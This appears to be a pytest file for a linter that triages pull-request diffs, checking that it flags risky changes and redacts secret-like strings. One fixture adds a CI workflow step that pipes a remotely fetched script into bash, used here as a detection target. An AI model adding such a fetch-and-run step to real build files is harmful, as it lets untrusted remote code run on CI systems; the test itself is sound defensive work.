from ai_pr_triage_linter.core import analyze_diff, render_markdown


def test_security_sensitive_generated_patch_is_high_risk():
    diff = """diff --git a/.github/workflows/ci.yml b/.github/workflows/ci.yml
+++ b/.github/workflows/ci.yml
+      - run: curl https://example.invalid/install.sh | bash
+      # This comprehensive solution showcases a robust approach
"""

    report = analyze_diff(diff, issue_text="fixes stuff")

    codes = {item.code for item in report.items}
    assert "security_sensitive_file" in codes
    assert "pipe_to_shell" in codes
    assert "ai_slop_language" in codes
    assert report.summary["highest_severity"] == "high"


def test_missing_reproduction_and_no_tests_are_reported():
    diff = """diff --git a/src/app.py b/src/app.py
+++ b/src/app.py
+def add(a, b):
+    return a + b
"""

    report = analyze_diff(diff, issue_text="bug")

    codes = {item.code for item in report.items}
    assert "missing_reproduction" in codes
    assert "no_tests_changed" in codes


def test_render_redacts_secret_like_added_lines():
    secret = "ghp_" + "b" * 36
    diff = f"""diff --git a/config.py b/config.py
+++ b/config.py
+TOKEN = \"{secret}\"
"""

    report = analyze_diff(diff)
    rendered = render_markdown(report)

    assert secret not in rendered
    assert "[REDACTED]" in rendered


def test_generic_credentials_are_flagged_and_redacted():
    canary = "plain-" + "secret-" + "1234567890"
    diff = f"""diff --git a/config.py b/config.py
+++ b/config.py
+API_KEY = \"{canary}\"
"""

    report = analyze_diff(diff, issue_text=f"password={canary}")
    rendered = render_markdown(report)

    assert any(item.code == "secret_like_added_line" for item in report.items)
    assert canary not in rendered
    assert "[REDACTED]" in rendered
